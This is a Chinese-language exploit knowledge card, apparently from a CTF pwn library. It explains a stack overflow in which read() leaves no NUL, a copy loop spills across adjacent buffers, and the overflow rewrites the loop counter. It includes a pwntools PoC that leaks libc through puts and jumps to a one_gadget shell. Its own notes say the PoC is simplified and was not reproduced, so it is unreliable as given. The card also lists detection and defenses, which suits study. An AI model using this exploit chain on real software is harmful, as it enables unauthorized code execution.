---
id: binary-pwn-stack-read-no-nul-cross-buffer-copy-overflow-onegadget
title: read 无 NUL 的跨缓冲区复制栈溢出：越界写改写循环变量延续拷贝，puts 指针泄露 libc 后 one_gadget
type: scenario
domain: binary
path: binary/pwn/stack
technique: read-no-nul-cross-buffer-copy-overflow-onegadget
tags:
- pwn
- stack-overflow
- read
- no-nul-terminator
- loop-variable-overwrite
- libc-leak
- one-gadget
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1094
  verified_at: '2026-12-12T22:12:28+08:00'
  notes: 已对照原文IDA代码与exp核对：read 0x200不补NUL跨s/s2复制、v4[526]与__int16 i相邻、KEY段预置0x14改写i低字节、VAL 512字节无NUL触发、puts泄露6字节减puts偏移、one_gadget=0x4f302均一致；卡内PoC对菜单交互做了简化（原文send p8(2)*4/p8(0)*4未体现），未复现
url: /docs/binary/pwn/stack/binary-pwn-stack-read-no-nul-cross-buffer-copy-overflow-onegadget/
draft: false
kb_aliases:
- read 不补 NUL 溢出
- KEY/VAL 两段解析溢出
- 循环变量被写穿
- 相邻栈缓冲区越界复制
- puts 地址泄露 libc
---

## 一句话结论

程序用 `read()` 读入 `KEY:`/`VAL:` 两段数据后按 `for (i=5; s[i]; ++i) dst[i-5]=s[i]` 逐字节复制且从不补 NUL：当第二段 512 字节无 NUL 时，`VAL` 的复制循环会越过 `s` 继续读取相邻的 `KEY` 缓冲区，把字节写到 `v4` 之外；目标末尾恰好是循环变量 `i` 的两个字节，改写它可让循环继续，把 `KEY` 缓冲区里预置的 8 字节地址逐字节写到 saved rbp/返回地址。配合程序 `puts(含 &puts 的缓冲区)` 泄露 libc 基址，最终 one_gadget 拿 shell。

## 原理

- **栈布局**：`s[512]` 在 rbp-0x610，`s2[512]` 紧随其后在 rbp-0x410，`v4[526]` 在 rbp-0x210 且末尾正好到 rbp-2，`__int16 i` 就在 rbp-2。三个缓冲区首尾相接。
- **read 不终止字符串**：`read(0, s, 0x200)` 最多读满 512 字节且不追加 `\0`。若发送 512 个非零字节，`s` 内没有终止符。
- **循环按输入判终止**：`if (!strncmp(s,"VAL: ",5)) for (i=5; s[i]; ++i) v4[i-5]=s[i];` 终止条件来自攻击者数据。`s[512]` 越界读到的正是相邻 `s2[0]`，于是循环会继续把 `s2` 的内容当作“VAL 内容”写进 `v4[507..]`。
- **写穿循环变量**：`v4[526]` 与 `v4[527]` 对应 `i` 的低/高字节。循环写到 `i=531` 时会覆写 `i` 本身；`KEY` 缓冲区在该偏移处预置的两个字节（如 `0x14 0x02`）把 `i` 改成更大的值，`++i` 后循环继续推进，随后每个字节依次写入 saved rbp（`v4[528..535]`）和返回地址（`v4[536..543]`）。
- **泄露先行**：函数先把 `&puts` 写入缓冲区并 `puts(s)`，`puts` 把指针的 6 个有效字节原样输出（高位 `\0` 截断），攻击者收到后减去 `libc.sym['puts']` 即得 libc 基址。
- **为什么成立**：`read` 的定长语义与“以 NUL 结尾”的字符串语义被混用；越界读把前一段攻击者数据变成后一段溢出的 payload，越界写又把相邻的控制变量变成可编程的循环条件——两段输入与栈布局共同构成整条利用链。

## 触发条件

- 输入用 `read`/`recv` 读入且长度可被填满，代码未按返回值补 NUL，后续用 `s[i] != 0` 之类循环处理。
- 存在前缀分支（`KEY:`、`VAL:`）且有两次读入，第一段数据被留在与第二段缓冲区相邻的栈位置。
- 溢出目标之后紧接着循环变量/长度变量等可影响控制流的数据；程序无 canary 或可先泄露。
- 另有 libc 地址泄露点（如把函数指针当字符串 `puts` 输出）。

## 利用步骤

1. 触发泄露：按程序菜单路径让它把 `&puts` 当字符串输出，接收 6 字节并补零，`libc_base = u64(leak) - libc.sym['puts']`。
2. 构造 `KEY` 段：`"KEY: "` + 填充字节把 `v4` 尾部填满（让后续字节落到 `i`）+ 两字节新计数值 + 8 字节 saved rbp + `p64(one_gadget+libc_base)`。该段被复制进 `s2`，成为后续越界复制的数据源。
3. 构造 `VAL` 段：`"VAL: "` + 507 个非零字节（加前缀共 512 字节），保证 `s` 中无 NUL。
4. 程序 `memset(s)` 后读入 `VAL`，复制循环越过 `s` 读 `s2`，写穿 `v4` 并改写 `i` 延续循环，最终返回地址跳到 one_gadget。

## PoC

```python
from pwn import *
context.arch = 'amd64'

io = process('./pwn')
libc = ELF('./libc.so.6')

# 1) 泄露 libc：程序 puts(&puts) 输出 6 字节指针
io.recvuntil(b'\n')
libc_base = u64(io.recv(6).ljust(8, b'\x00')) - libc.sym['puts']
one_gadget = libc_base + 0x4f302

# 2) KEY 段被复制进 s2，充当后续越界写入的数据源：
#    填满 v4 尾部 + 改写 i 的两字节 + saved rbp + 返回地址
payload_key  = b'KEY: ' + b'a' * 19
payload_key += p8(0x14) + p8(0x02)      # 覆写循环变量 i，使循环继续
payload_key += b'c' * 8                 # saved rbp
payload_key += p64(one_gadget)          # 返回地址
io.send(payload_key)

# 3) VAL 段 512 字节无 NUL，触发跨缓冲区越界复制
io.send(b'VAL: ' + b'b' * 507)
io.interactive()
```

## 变体与关联

- 变体：`read`/`recv` 无 NUL 也常见于 `recv` 处理网络包、`fread` 读文件头等场景；随后调用 `strcpy`、`strlen`、`sscanf %s`、循环复制都会越界。
- 变体：越界写到的相邻对象可能是循环变量、长度字段、函数指针、canary 低字节等，按布局选择利用方式。
- 关联：[[binary-pwn-stack-strncmp-nullbypass-buf7-length-read-overflow-ret2libc]]（NUL 截断与长度控制）、[[binary-pwn-stack-canary-lowbyte-nul-overwrite-string-leak]]（低字节覆写与字符串泄露）、[[binary-pwn-format-string-canary-libc-leak-rop-system]]（泄露 + ROP）。
- 边界：代码按 `read` 返回值处理长度或手动补 `\0`、循环使用显式长度、目标缓冲区后无敏感对象、或开启 canary/ASLR 且无泄露点时手法失效或需换利用方式。

## 检测与防御

- 检测：静态上关注 `read/recv/fread` 之后未按返回值截断的缓冲区被字符串循环/函数使用；动态上观察超长无 NUL 输入触发的跨缓冲区复制与返回地址异常。
- 防御：`read` 后强制 `buf[n] = '\0'` 或使用显式长度；复制循环加边界判断（`i < sizeof(dst)-1`）；开启 canary、PIE、RELRO，`-D_FORTIFY_SOURCE=2`；不要把函数指针以字符串形式输出。
